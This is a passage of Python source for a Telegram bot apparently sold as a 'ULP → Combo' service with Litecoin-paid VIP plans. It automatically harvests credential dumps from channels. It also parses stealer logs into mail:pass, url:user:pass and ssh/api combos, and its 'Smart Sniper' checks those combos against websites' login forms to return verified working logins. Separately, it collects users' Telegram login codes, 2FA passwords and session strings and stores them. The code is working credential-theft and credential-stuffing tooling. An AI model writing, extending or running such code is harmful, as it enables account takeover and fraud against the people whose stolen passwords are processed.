    min_mb = float(os.environ.get("HUNT_MIN_MB", "0.1"))
    fresh = ulp_hunt.select_new_hits(hits, known, max_files, max_mb,
                                     min_mb=min_mb)
    if not fresh:
        logger.info("auto-hunt: %d new msgs scanned, nothing to archive",
                    len(hits))
        return

    uid = _auto_hunt_owner_uid()
    work = tempfile.mkdtemp(prefix="autohunt_")
    # parallel downloads — process everything, no waiting
    conc = max(1, int(os.environ.get("HUNT_FETCH_CONCURRENCY", "4")))
    sem = asyncio.Semaphore(conc)
    archived: list[tuple[dict, dict]] = []

    async def _process(h: dict):
        async with sem:
            try:
                local = await ulp_hunt.fetch(client, h, work)
                rec = await asyncio.to_thread(
                    ulp_store.store_ulp, uid, local, h["name"],
                    origin=ulp_hunt.origin_of(h))
                if rec.get("stored"):
                    archived.append((h, rec))
                else:
                    logger.warning("auto-hunt: %s not archived (%s)",
                                   h["name"], rec.get("reason"))
            except Exception as exc:
                logger.warning("auto-hunt: fetch %s failed: %s",
                               h.get("name"), exc)

    try:
        await asyncio.gather(*[_process(h) for h in fresh])
    finally:
        shutil.rmtree(work, ignore_errors=True)

    # Record this pass for /huntlog
    archived_names = [h["name"] for h, _ in archived]
    await asyncio.to_thread(
        smartdb.hunt_pass_add, len(picks), len(hits), len(archived),
        archived_names
    )

    if archived:
        lines = ["📦 Auto-hunt · "
                 f"{len(archived)} new ULP{'s' if len(archived) != 1 else ''} "
                 "archived:", ""]
        sent_count = 0
        send_mb = int(os.environ.get("HUNT_AUTO_SEND_MB", "20"))
        for h, rec in archived:
            size_mb = rec["size"] / 1_048_576
            lines.append(
                f"• {h['name']} ({size_mb:,.0f} MB) → "
                f"#{rec['id']}"
            )
            # Auto-send files <= HUNT_AUTO_SEND_MB to owner chat
            if size_mb <= send_mb and sent_count < 10:  # cap at 10 files/pass
                try:
                    await bot.send_document(
                        uid, rec["path"],
                        caption=f"Auto-hunt: {h['name']} ({size_mb:,.1f} MB)"
                    )
                    sent_count += 1
                except Exception as exc:
                    logger.warning("auto-hunt: send %s failed: %s",
                                   h["name"], exc)
        lines.append(f"\nAll: /dumps · pull one: /getdump <id>")
        if sent_count:
            lines.append(f"📎 {sent_count} file{'s' if sent_count != 1 else ''} sent above (≤{send_mb} MB)")
        try:
            await bot.send_message(uid, "\n".join(lines))
        except Exception as exc:
            logger.warning("auto-hunt: owner ping failed: %s", exc)
    logger.info("auto-hunt: %d/%d fresh archived", len(archived), len(fresh))


async def auto_hunt_loop(bot) -> None:
    """Auto-hunt — files just appear in /dumps by themselves.
    First pass ~5 s after start (no waiting); then every
    HUNT_AUTO_INTERVAL seconds (default 600). Runs are strictly
    sequential, so they can't overlap."""
    await asyncio.sleep(5)
    while True:
        try:
            await auto_hunt_run(bot)
        except Exception:
            logger.exception("auto-hunt pass failed")
        await asyncio.sleep(int(os.environ.get("HUNT_AUTO_INTERVAL", "600")))


async def cmd_lock(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    """Maintenance mode: regular users see a maintenance message."""
    if not await _require_admin(update):
        return
    msg = update.message.text.split(maxsplit=1)
    set_locked(True, msg[1] if len(msg) > 1 else "")
    await reply_html(update.message,
        f"{e('lock')} 🔒 <b>Bot locked.</b> Regular users now see maintenance mode.")


async def cmd_unlock(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    if not await _require_admin(update):
        return
    set_locked(False)
    await reply_html(update.message,
        f"{e('ok')} 🔓 <b>Bot unlocked.</b> Everyone can use it again.")


async def cmd_broadcast(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not await _require_admin(update):
        return
    args = update.message.text.split(maxsplit=1)
    if len(args) < 2 or not args[1].strip():
        await update.message.reply_text("Usage: /broadcast <message text>")
        return
    ctx.user_data["adm_broadcast"] = args[1].strip()
    kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("📣 Send to ALL users ✅", callback_data="adm:bcast_yes")],
        [InlineKeyboardButton("❌ Cancel ✖️", callback_data="adm:bcast_no")],
    ])
    await reply_html(update.message,
        f"{e('mega')} <b>Preview:</b>\n\n{esc(args[1].strip())}\n\n"
        f"{e('users')} Send to <b>all bot users</b>?",
        reply_markup=kb)


async def cmd_demo(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Admin-only: preview every payment/user message right here."""
    if not await _require_admin(update):
        return
    uid = update.effective_user.id
    bot = ctx.bot
    await send_html(bot, uid,
        f"{e('eyes')} <b>🎬 DEMO — message previews</b>\n"
        f"<i>Only you see this. This is exactly what users get.</i>")

    # 1 — start (visitor)
    await send_html(bot, uid,
        f"{e('wave')} <b>Welcome to ⚡ ULP → Combo Bot!</b> {e('rocket')}\n\n"
        f"{e('box')} Send me a <code>.txt</code> file, an archive "
        f"(<code>.zip .rar .7z</code>), or a direct download link — "
        f"I'll extract <code>mail:pass</code> / <code>user:pass</code> (no @) / <code>phone:pass</code> / <code>id:pass</code> or full ULP.\n\n"
        f"{e('free')} <b>Free tier:</b> 1/1 extraction left today.\n"
        f"{e('diamond')} Want unlimited? Check the plans below 👇",
        reply_markup=_start_keyboard())

    # 2 — plans
    await send_plans(update.message)

    # 3 — invoice (demo QR + caption)
    demo_sat = 12345678
    demo_addr = plans.LTC_ADDRESS
    demo_amount = ltcpay.fmt_ltc(demo_sat)
    qr = ltcpay.make_qr(demo_addr, demo_sat)
    demo_cap = (
        f"{e('cart')} <b>1 Week</b> — <b>$3</b> (≈ {demo_amount} LTC)\n\n"
        f"{e('money')} <b>Send EXACTLY this amount:</b>\n"
        f"<code>{demo_amount}</code> LTC\n\n"
        f"{e('link')} <b>To this address:</b>\n<code>{esc(demo_addr)}</code>\n\n"
        f"{e('spark')} The exact amount is <b>unique to your order</b> — "
        f"VIP unlocks <b>automatically</b> after 1 confirmation(s).\n"
        f"{e('alarm')} Price locked for 60 min. Scan the QR or tap the button below 👇\n\n"
        f"<i>(demo invoice — do not pay)</i>"
    )
    demo_kb = InlineKeyboardMarkup([
        [InlineKeyboardButton("💰 Open in wallet 📲", callback_data="demo:noop")],
        [InlineKeyboardButton("✅ I've paid — check now 🔍", callback_data="demo:noop")],
        [InlineKeyboardButton("🔄 Change plan 💎", callback_data="demo:noop")],
    ])
    await bot.send_photo(uid, photo=qr, caption=demo_cap,
                         parse_mode=ParseMode.HTML, reply_markup=demo_kb)

    # 4 — payment detected
    await send_html(bot, uid,
        f"{e('eyes')} <b>Your payment was detected!</b> {e('party')}\n\n"
        f"{e('timer')} Waiting for <b>1</b> confirmation(s) on the Litecoin network "
        f"— usually ~2–3 minutes.\n"
        f"{e('bolt')} Your VIP will unlock <b>automatically</b>, nothing to do.\n\n"
        f"{e('link')} TX: <code>demo-txid-1234</code>")

    # 5 — payment confirmed / VIP
    await send_html(bot, uid,
        f"{e('party')} <b>PAYMENT CONFIRMED — YOU ARE NOW VIP!</b> {e('crown')}\n\n"
        f"{e('diamond')} Plan: <b>1 Week</b>\n"
        f"{e('alarm')} Active until <code>2099-01-01</code> (UTC)\n\n"
        f"{e('spark')} <b>Your VIP perks:</b>\n{_VIP_PERKS}\n"
        f"{e('rocket')} Send a <code>.txt</code>, archive, or link to start!")

    await send_html(bot, uid, f"{e('ok')} 🎬 Demo finished.")


async def cmd_login(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    """/login [+PhoneNumber] — link a Telegram user session (any user)."""
    uid = update.effective_user.id
    gate = _access_gate(uid)
    if gate:
        await reply_html(update.message, gate)
        return

    _connect_pending.discard(uid)
    args = (update.message.text or "").split(maxsplit=1)
    if len(args) == 2 and args[1].strip():
        await _begin_login(update.message, uid, args[1].strip())
        return

    await _discard_pending(uid)
    _login_pending[uid] = {"step": "wait_phone"}
    await reply_html(update.message, _LOGIN_PHONE_PROMPT)


async def _begin_login(message, uid: int, phone: str):
    """Ask Telegram for a login code and store the pending client."""
    phone = re.sub(r"[^\d+]", "", phone)
    if not phone.startswith("+") or len(phone) < 8:
        await reply_html(message,
            f"{e('no')} Phone must be international format — e.g. <code>+15550101234</code>.")
        return

    from pyrogram import Client as _PyroClient
    api_id = int(os.getenv("TELEGRAM_API_ID", "2040"))
    api_hash = os.getenv("TELEGRAM_API_HASH", "b18441a1ff607e10a989891a5462e627")
    await reply_html(message, f"{e('hourglass')} Sending your login code to {esc(phone)}…")
    try:
        await _discard_pending(uid)
        tmp = _PyroClient(name=f"login_{uid}", api_id=api_id, api_hash=api_hash,
                          in_memory=True, no_updates=True)
        await tmp.connect()
        sent = await tmp.send_code(phone)
    except Exception as exc:
        _login_pending.pop(uid, None)
        await reply_html(message,
            f"{e('no')} Could not send the code: {esc(str(exc))}\nTry /login again.")
        return

    _login_pending[uid] = {
        "client": tmp,
        "phone": phone,
        "phone_code_hash": sent.phone_code_hash,
        "step": "wait_code",
    }
    await reply_html(message,
        f"{e('ok')} <b>📨 Login code sent to {esc(phone)}</b>\n\n"
        f"{e('timer')} <i>The code expires in ~1–2 min — send it here right away.</i>\n"
        f"{e('lock')} <i>Two-step verification on? After the code, send your Telegram password.</i>\n"
        f"{e('info')} <i>Enter the code ONLY ONCE — re-running /login or typing it twice "
        "makes Telegram block the login as \"previously shared\".</i>")


async def _finish_login(update: Update, uid: int, tmp):
    """Export the session string, save it to smartdb, clean up."""
    try:
        session_string = await tmp.export_session_string()
    finally:
        try:
            await tmp.disconnect()
        except Exception:
            pass
    pending = _login_pending.pop(uid, None) or {}
    phone = pending.get("phone", "")
    try:
        smartdb.save_session(uid, session_string, phone=phone)
    except Exception as exc:
        logger.warning("Could not store session for %s: %s", uid, exc)
        await update.message.reply_text(
            f"Signed in, but the session could not be saved: {exc}")
        return

    await reply_html(update.message,
        f"{e('ok')} <b>Logged in.</b>\n"
        f"{e('bolt')} Your session is linked to your account and used for fast "
        "large-file downloads.\n"
        f"{e('lock')} Send /logout any time to unlink it.")


async def cmd_logout(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    _connect_pending.discard(uid)
    try:
        had = smartdb.has_session(uid)
        smartdb.delete_session(uid)
    except Exception:
        had = False
    if had:
        await reply_html(update.message, f"{e('ok')} Your Telegram session has been removed.")
    else:
        await reply_html(update.message, f"{e('info')} No Telegram session is linked to your account.")


async def cmd_connect(update: Update, _ctx: ContextTypes.DEFAULT_TYPE):
    """/connect [session_string] — link a Telegram account from an existing session.

    Instead of the live code+2FA /login flow (which Telegram's anti-code-sharing
    security can block as "previously shared"), the user pastes an
    already-authenticated session string — exported from Telegram Premium, a
    chatbot manager, or pyrogram's export_session_string. The bot validates it
    by actually connecting with it, then stores it so every download reuses it.
    """
    uid = update.effective_user.id
    gate = _access_gate(uid)
    if gate:
        await reply_html(update.message, gate)
        return

    args = (update.message.text or "").split(maxsplit=1)
    if len(args) == 2 and args[1].strip():
        await _import_session(update, uid, args[1])
        return

    _connect_pending.add(uid)
    await reply_html(update.message, _CONNECT_SESSION_PROMPT)


async def _import_session(update: Update, uid: int, raw: str):
    """Validate a pasted session string and store it as the user's managed session."""
    _connect_pending.discard(uid)
    session = "".join(raw.split())          # strip pasted newlines / spaces
    if not session:
        await reply_html(update.message,
            f"{e('no')} Empty — send the session string (one long token).")
        return

    await reply_html(update.message,
        f"{e('hourglass')} <b>Validating session…</b>\n"
        f"{e('info')} Connecting to Telegram with this session to confirm it's live.")
    try:
        from tg_downloader import _get_user_client
        cl, _ = await _get_user_client(session)
        if cl is None:
            raise RuntimeError("session rejected by Telegram (invalid or logged out)")
        me = await cl.get_me()
        phone = getattr(me, "phone", None) or ""
        name  = getattr(me, "full_name", None) or getattr(me, "first_name", None) or ""
    except Exception as exc:
        await reply_html(update.message,
            f"{e('no')} <b>Session could not be validated:</b> {esc(str(exc))}\n"
            f"{e('info')} Make sure you pasted the <i>full</i> session string and that "
            "the account it belongs to hasn't been logged out.")
        return

    try:
        smartdb.save_session(uid, session, phone=phone)
    except Exception as exc:
        logger.warning("Could not store imported session for %s: %s", uid, exc)
        await reply_html(update.message,
            f"{e('no')} Session is valid but could not be saved: {esc(str(exc))}")
        return

    who = f" <b>{esc(name)}</b>" if name else ""
    ph  = f" 📱 {esc(phone)}" if phone else ""
    await reply_html(update.message,
        f"{e('ok')} <b>🔗 Account connected{who}{ph}.</b>\n\n"
        f"{e('rocket')} Full-speed downloads are now linked to this account — "
        "no more login codes, no 2FA.\n"
        f"{e('lock')} Remove it any time with /logout.")


async def _handle_login_code(update: Update, text: str):
    """Consume text while a user is inside the /login flow."""
    from pyrogram.errors import SessionPasswordNeeded

    uid   = update.effective_user.id
    state = _login_pending.get(uid)
    if not state:
        return False

    # step 0 — phone number
    if state.get("step") == "wait_phone":
        await _begin_login(update.message, uid, text)
        return True

    tmp = state.get("client")

    # ── waiting for 2FA password ──────────────────────────────────────────
    if state.get("step") == "wait_password":
        tries = int(state.get("pw_tries", 0)) + 1
        try:
            await tmp.check_password(text.strip())
            await _finish_login(update, uid, tmp)
        except Exception as exc:
            err = str(exc)
            if "INVALID_PASSWORD" in err and tries < 3:
                state["pw_tries"] = tries
                await reply_html(update.message,
                    f"{e('no')} <b>❌ Wrong password</b> — {3 - tries} try(ies) left.\n"
                    f"{e('lock')} Send your Telegram 2FA password again:")
            else:
                await update.message.reply_text(
                    f"❌ 2FA password rejected after {min(tries, 3)} tries.\n"
                    f"Try /login again.")
                try:
                    await tmp.disconnect()
                except Exception:
                    pass
                _login_pending.pop(uid, None)
        return True

    # ── waiting for the code ──────────────────────────────────────────────
    code            = text.strip().replace(" ", "")
    phone           = state["phone"]
    phone_code_hash = state["phone_code_hash"]
    try:
        await tmp.sign_in(phone, phone_code_hash, code)
        await _finish_login(update, uid, tmp)
    except Exception as exc:
        err = str(exc)
        if "PHONE_CODE_EXPIRED" in err:
            # Genuine timing issue: the code sat too long. Safe to request a
            # fresh one and let the user keep going.
            try:
                sent = await tmp.send_code(phone)
                state["phone_code_hash"] = sent.phone_code_hash
            except Exception as exc2:
                await update.message.reply_text(
                    f"Could not resend the code: {exc2}\nTry /login again.")
                try:
                    await tmp.disconnect()
                except Exception:
                    pass
                _login_pending.pop(uid, None)
                return True
            await reply_html(update.message,
                f"{e('no')} <b>📨 Code expired</b> — I've just sent you a fresh one.\n"
                f"{e('ok')} Send me the new code you just received.")
        elif "PHONE_CODE_INVALID" in err:
            # NOT a timing issue. Telegram's "previously shared" security block
            # (or a genuinely wrong/stale code). Resending does NOT clear it —
            # it just mints more blocked codes. Stop, be honest, and tell the
            # user to wait for the cooldown, then do ONE clean attempt.
            await update.message.reply_text(
                "🛑 This isn't an expired code — Telegram is blocking the sign-in "
                "for security (\"previously shared\": an incomplete attempt earlier, "
                "or the code was entered in more than one place).\n\n"
                "Resending won't fix it. Do this instead:\n"
                "1️⃣ Stop — don't run /login again right now.\n"
                "2️⃣ Wait ~2–5 min so Telegram's security cooldown lifts.\n"
                "3️⃣ Run /login ONCE, and enter the new code EXACTLY ONCE.\n"
                "⚠️ If you re-ran /login while waiting, the older code is dead — "
                "only the newest one works.")
            try:
                await tmp.disconnect()
            except Exception:
                pass
            _login_pending.pop(uid, None)
        elif "SESSION_PASSWORD_NEEDED" in err or "PASSWORD_NEEDED" in err:
            state["step"] = "wait_password"
            state["pw_tries"] = 0
            await reply_html(update.message,
                f"{e('lock')} <b>🔐 Two-step verification is on.</b>\n"
                "Send me your Telegram password (3 tries):")
        else:
            await update.message.reply_text(f"❌ Login error: {exc}\nTry /login again.")
            try:
                await tmp.disconnect()
            except Exception:
                pass
            _login_pending.pop(uid, None)
    return True


async def cmd_logs_ulp(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Force full ULP extraction mode for next file (stealer logs / big zips)."""
    if not is_authorised(update.effective_user.id):
        await send_plans(update.message)
        return
    ctx.user_data["combo_mode"] = "full"
    ctx.user_data["logs_ulp"] = True
    _set_state(ctx, S.WAIT_KEYWORD) if False else None
    await update.message.reply_markdown(
        "🧾 *Logs → ULP mode*\n"
        "Send a stealer log / ULP archive (zip rar 7z) or link.\n"
        "Output: `url:user:pass` full lines.\n"
        "If the archive has a password, send it when asked."
    )


async def cmd_coupons(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    if not is_authorised(update.effective_user.id):
        await send_plans(update.message)
        return
    ctx.user_data["want_coupons"] = True
    await update.message.reply_markdown(
        "🎟️ *Coupon extract*\n"
        "Send a log archive or .txt — I will extract promo/coupon codes."
    )

async def cmd_combo_mode(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    current = _mode(ctx)
    await reply_html(update.message, _combo_mode_text(current),
                     reply_markup=_kb_combo_mode(current))

async def cmd_cancel(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    task: asyncio.Task | None = ctx.user_data.get("_active_task")
    if task and not task.done():
        task.cancel()
        await update.message.reply_text("🛑 Cancelling download…")
        # _reset() will be called by the handler once CancelledError is caught
    else:
        uid = update.effective_user.id if update.effective_user else update.effective_chat.id
        n = await _persist_session_ulps(ctx, uid)
        _reset(ctx)
        txt = "✅ Cancelled. Send a new file or link."
        if n:
            txt += f"\n📦 {n} ULP file(s) kept in storage."
        await update.message.reply_text(txt)


async def cmd_batchfiles(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/batchfiles — collect multiple Telegram files then extract all at once."""
    if not is_authorised(update.effective_user.id):
        await send_plans(update.message, note="📂 Batch files is a VIP feature.")
        return
    if _in_batch(ctx) or _state(ctx) == S.COLLECT_FILES:
        await reply_html(update.message,
            f"{e('warn')} <b>Already collecting or processing files.</b>\n"
            f"{e('info')} <i>Use /cancel to start over.</i>")
        return
    _reset(ctx)
    _make_tmp(ctx)
    ctx.user_data["batchfiles_queue"] = []   # list of {file_id, name, size}
    _set_state(ctx, S.COLLECT_FILES)
    await reply_html(update.message, card("box", "BATCH FILES", (
        f"Send your files one by one — any size, up to 50 GB total.\n"
        f"When you're done, send <code>/done</code> to start extracting.\n\n"
        f"{e('info')} <i>/cancel aborts the batch.</i>")))


async def cmd_done(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/done — finish collecting files and ask for keyword."""
    if _state(ctx) != S.COLLECT_FILES:
        await reply_html(update.message,
            f"{e('info')} <i>Use /done after /batchfiles to start processing the collected files.</i>")
        return
    queue = ctx.user_data.get("batchfiles_queue", [])
    if not queue:
        await reply_html(update.message,
            f"{e('warn')} <b>No files collected yet.</b>  Send at least one file first.")
        return
    total_mb = sum(f["size"] for f in queue) / 1_048_576
    _set_state(ctx, S.WAIT_KEYWORD)
    ctx.user_data["batchfiles_mode"] = True
    await reply_html(update.message, card("check", "FILES READY", (
        f"{e('box')} <b>{len(queue)} file(s)</b>  ·  <code>{total_mb:.0f} MB</code>\n\n"
        f"{e('search')} <b>Which keywords should I extract from all files?</b>\n"
        f"{e('idea')} <i>One or more, comma-separated:</i>\n"
        f"<code>netflix, spotify, gmail.com</code>\n"
        f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code>")))


async def cmd_batch(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """Handle /batch url1 ; url2 ; url3 — download and process sequentially."""
    if not is_authorised(update.effective_user.id):
        await send_plans(update.message, note="📋 Batch links is a VIP feature.")
        return
    text = update.message.text or ""
    # Strip the command prefix (/batch or /batch@botname)
    parts = text.split(None, 1)
    if len(parts) < 2 or not parts[1].strip():
        await reply_html(update.message,
            f"{e('warn')} <b>Usage</b>  ·  <code>/batch url1 ; url2 ; url3</code>\n"
            f"{e('info')} <i>Give at least 2 URLs separated by <code>;</code>.</i>")
        return

    raw_urls = [u.strip() for u in parts[1].split(";") if u.strip()]
    urls = [u for u in raw_urls if u.startswith(("http://", "https://"))]

    if len(urls) < 2:
        await reply_html(update.message,
            f"{e('warn')} <b>Need at least 2 valid links.</b>\n"
            f"{e('info')} <i>Separate them with <code>;</code> — or send a single link directly.</i>")
        return

    if _in_batch(ctx):
        current  = ctx.user_data.get("batch_current", 1)
        total_ex = ctx.user_data.get("batch_total", "?")
        await reply_html(update.message,
            f"{e('warn')} <b>A batch is already running</b>  ·  <i>file {current}/{total_ex}</i>\n"
            f"{e('info')} <i>Use /cancel to stop it before starting a new one.</i>")
        return

    _reset(ctx)
    ctx.user_data["batch_urls_pending"] = urls
    _set_state(ctx, S.WAIT_KEYWORD)
    await reply_html(update.message, card("list", "LINKS QUEUED", (
        f"{e('link')} <b>{len(urls)} links</b> ready to download\n\n"
        f"{e('search')} <b>Which keywords should I extract?</b>\n"
        f"{e('idea')} <i>One or more, comma-separated — each file is downloaded &amp; extracted automatically:</i>\n\n"
        f"<code>netflix, spotify, gmail.com</code>\n"
        f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code>")))


# ── File / Link received ──────────────────────────────────────────────────────

async def _handle_input(update: Update, ctx: ContextTypes.DEFAULT_TYPE,
                        local_path: str, file_name: str, file_size: int,
                        batch_info: dict = None):
    """Common handler after we have a local file at local_path."""
    ctx.user_data["file_path"]  = local_path
    ctx.user_data["file_name"]  = file_name

    if is_archive(file_name):
        ctx.user_data["source"] = "archive"
        size_mb = file_size / 1_048_576
        await reply_html(update.effective_message,
            f"{e('box')} <b>{esc(file_name)}</b>  ·  <code>{size_mb:.1f} MB</code>\n"
            f"{DIV}\n"
            f"{e('lock')} <b>Is this archive password protected?</b>",
            reply_markup=_kb_password(),
        )
    else:
        # Treat as txt
        ctx.user_data["source"] = "txt"
        await _load_txt_and_ask(update, ctx, local_path, file_name,
                                batch_info=batch_info)


async def _load_txt_and_ask(update: Update, ctx: ContextTypes.DEFAULT_TYPE,
                             txt_path: str, file_name: str,
                             batch_info: dict = None):
    """Load txt lines into user_data, then show the domain menu."""
    try:
        # Stream line-by-line — avoids doubling RAM usage on large files
        with open(txt_path, "r", encoding="utf-8", errors="replace") as fh:
            lines = [ln.rstrip("\r\n") for ln in fh if ln.strip()]
    except Exception as e:
        await update.effective_message.reply_text(f"❌ Could not read file: {e}")
        _reset(ctx)
        return

    if not lines:
        await update.effective_message.reply_text("⚠️ File is empty.")
        _reset(ctx)
        return

    ctx.user_data["lines"] = lines
    await _show_domain_menu(update.effective_message, ctx, lines, file_name,
                            batch_info=batch_info)


async def _show_domain_menu(msg, ctx: ContextTypes.DEFAULT_TYPE,
                             lines: list, file_name: str,
                             batch_info: dict = None):
    """Show file stats + top domain buttons. User can tap or type a keyword.
    batch_info: optional dict {current, total} — adds a Next File button.
    """
    s   = await asyncio.to_thread(get_stats, lines)
    top = s["top_domains"]

    _set_state(ctx, S.WAIT_KEYWORD)

    batch_label = ""
    if batch_info:
        batch_label = f"  ·  <i>file {batch_info['current']}/{batch_info['total']}</i>"

    fsize = ctx.user_data.get("pending_tg_size") or (
        os.path.getsize(ctx.user_data["file_path"])
        if ctx.user_data.get("file_path") and os.path.exists(ctx.user_data.get("file_path", ""))
        else 0
    )
    size_str = f"{fsize / 1_048_576:.0f} MB" if fsize else ""
    approx   = "~" if s.get("sampled") else ""

    header = (
        f"{e('ok')} <b>{esc(file_name)}</b>{batch_label}\n"
        f"{DIV}\n"
        f"{e('chart')} <b>Lines</b>   {s['total']:,}\n"
        f"{e('box')} <b>Combos</b>  {approx}{s['combos']:,}\n"
        f"{e('diamond')} <b>Unique</b>  {approx}{s['unique']:,}\n"
        f"{e('search')} <b>Format</b>  <code>{esc(s['format'])}</code>\n"
        + (f"{e('note')} <b>Size</b>    <code>{size_str}</code>\n" if size_str else "")
        + f"{DIV}\n"
        f"{e('idea')} <i>Type keywords (comma = several) — e.g.</i> <code>netflix, spotify</code>\n"
        f"{e('settings')} <i>Special:</i> <code>ip</code> · <code>ssh</code> · <code>api</code> — or tap a button"
    )

    kb = _kb_domains(top, batch_info=batch_info)
    await reply_html(msg, header, reply_markup=kb)


# ── Smart Sniper ─────────────────────────────────────────────────────────────

def _kb_snipe(top_domains: list) -> InlineKeyboardMarkup:
    rows, pair = [], []
    for d in top_domains[:12]:
        pair.append(InlineKeyboardButton(f"🎯 {d}", callback_data=f"snipe:dom:{d}"))
        if len(pair) == 2:
            rows.append(pair)
            pair = []
    if pair:
        rows.append(pair)
    rows.append([InlineKeyboardButton("🌐 All loaded lines", callback_data="snipe:all")])
    rows.append([InlineKeyboardButton("⬅️ Back", callback_data="snipe:back")])
    return InlineKeyboardMarkup(rows)


def _snipe_card(res, label: str) -> str:
    total = res.total or 1
    pct = int(100 * res.checked / total)
    bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
    lines = [
        f"{e('snipe')} <b>Smart Sniper — {esc(label)}</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"[{bar}] {pct}%",
        f"{e('chart')} Checked : <b>{res.checked:,}</b> / {res.total:,}",
        f"{e('ok')} Hits    : <b>{res.hits:,}</b>",
        f"{e('no')} Fails   : <b>{res.fails:,}</b>",
        f"{e('hint')} Unknown : <b>{res.unknown:,}</b>",
        f"{e('refresh')} Cached  : <b>{res.cached:,}</b>",
    ]
    if res.skipped:
        lines.append(f"{e('info')} Skipped : <b>{res.skipped:,}</b> (no URL / android ULP)")
    if res.blocked:
        lines.append(f"{e('shield')} Paused  : <b>{res.blocked:,}</b> (site pushed back)")
    lines.append("━━━━━━━━━━━━━━━━━━━━")
    if res.hit_list:
        lines.append(f"{e('trophy')} Hits are in the attached .txt — "
                     f"{e('check')} verified logins only.")
    elif not res.total:
        lines.append(f"{e('warn')} No usable targets. Lines need a URL "
                     "(use `/combo_mode` → url:user:pass) or pick a domain from the menu.")
    else:
        lines.append(f"{e('info')} No working logins in this batch.")
    return "\n".join(lines)


async def _run_sniper(msg, ctx, uid: int, domain: str, source_name: str):
    """Run the Smart Sniper over the loaded lines for one domain (VIP)."""
    if not (is_authorised(uid) or is_admin(uid)):
        await send_plans(msg, note="🎯 Smart Sniper is a VIP feature.")
        return

    if domain == "*":
        domain = ""
    label = domain or "ALL"
    lines = ctx.user_data.get("lines", [])
    fpath = ctx.user_data.get("file_path")

    if lines:
        if domain:
            subset, _lbl = await asyncio.to_thread(combo_extract, lines, domain, True)
        else:
            subset = list(lines)
    elif fpath and os.path.exists(fpath) and domain:
        await reply_html(msg, f"{e('snipe')} Loading <b>{esc(domain)}</b> combos from file…")
        try:
            subset, _lbl = await asyncio.to_thread(combo_extract_file, fpath, domain, True)
        except Exception as exc:
            await msg.reply_text(f"❌ Could not read the file: {exc}")
            return
    else:
        await reply_html(msg, f"{e('warn')} No file loaded — send a .txt / archive / link first, "
                              "then use /snipe <domain>.")
        return

    if not subset:
        await reply_html(msg, f"{e('warn')} No lines matched <b>{esc(label)}</b>.")
        return

    status = await reply_html(msg, f"{e('snipe')} <b>Smart Sniper — {esc(label)}</b>\nBooting…")
    job_id = smartdb.new_job(uid, domain, min(len(subset), sniper_mod.MAX_TARGETS))
    last = {"t": 0.0}

    async def on_progress(res):
        now = time.time()
        if now - last["t"] < 1.5:
            return
        last["t"] = now
        try:
            smartdb.update_job(job_id, res.checked, res.hits)
        except Exception:
            pass
        pct = int(100 * res.checked / max(1, res.total))
        bar = "█" * (pct // 5) + "░" * (20 - pct // 5)
        try:
            await status.edit_text(
                f"{e('snipe')} <b>Smart Sniper — {esc(label)}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"[{bar}] {pct}%\n"
                f"{e('chart')} Checked : <b>{res.checked:,}</b> / {res.total:,}\n"
                f"{e('ok')} Hits    : <b>{res.hits:,}</b>\n"
                f"{e('no')} Fails   : <b>{res.fails:,}</b>\n"
                f"{e('refresh')} Cached  : <b>{res.cached:,}</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━",
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass

    try:
        res = await sniper_mod.snipe_lines(
            subset, domain=domain, user_id=uid, on_progress=on_progress,
        )
    except asyncio.CancelledError:
        try:
            smartdb.update_job(job_id, 0, 0, "cancelled")
        except Exception:
            pass
        raise
    except Exception as exc:
        logger.exception("sniper failed")
        try:
            smartdb.update_job(job_id, 0, 0, "error")
        except Exception:
            pass
        await reply_html(msg, f"{e('no')} Sniper error: {esc(str(exc))}")
        return

    try:
        smartdb.update_job(job_id, res.checked, res.hits, "done")
    except Exception:
        pass

    try:
        await status.edit_text(_snipe_card(res, label), parse_mode=ParseMode.HTML)
    except Exception:
        try:
            await reply_html(msg, _snipe_card(res, label))
        except Exception:
            pass

    if res.hit_list:
        safe = (domain or "all").replace(".", "_")[:30]
        body = sniper_mod.format_hits(res, header=f"Smart Sniper hits — {label}")
        try:
            await ctx.bot.send_document(
                chat_id=msg.chat.id,
                document=io.BytesIO(body.encode()),
                filename=f"snipe_{safe}_hits.txt",
                caption=f"🎯 {res.hits:,} hits · {res.checked:,} checked · {label}",
            )
        except Exception:
            logger.exception("sniper hit file send failed")
            await reply_html(msg, f"{e('doc')} Hit list (copy):\n<pre>{esc(body[:3500])}</pre>")


async def cmd_snipe(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    """/snipe [domain] — Smart Sniper over the loaded extraction."""
    uid = update.effective_user.id
    gate = _access_gate(uid)
    if gate:
        await reply_html(update.message, gate)
        return
    if not (is_authorised(uid) or is_admin(uid)):
        await send_plans(update.message, note="🎯 Smart Sniper is a VIP feature.")
        return

    msg  = update.effective_message
    args = (update.message.text or "").split(maxsplit=1)
    if len(args) < 2 or not args[1].strip():
        lines = ctx.user_data.get("lines", [])
        if not lines:
            await reply_html(msg, f"{e('warn')} Send a .txt / archive / link first, "
                                  "then use /snipe &lt;domain&gt;.")
            return
        s = await asyncio.to_thread(get_stats, lines)
        await reply_html(msg,
            f"{e('snipe')} <b>Smart Sniper</b>\n"
            "Pick a domain to test its combos against the site's login form:",
            reply_markup=_kb_snipe(s["top_domains"]))
        return

    target = args[1].strip()
    if target.startswith(("http://", "https://")):
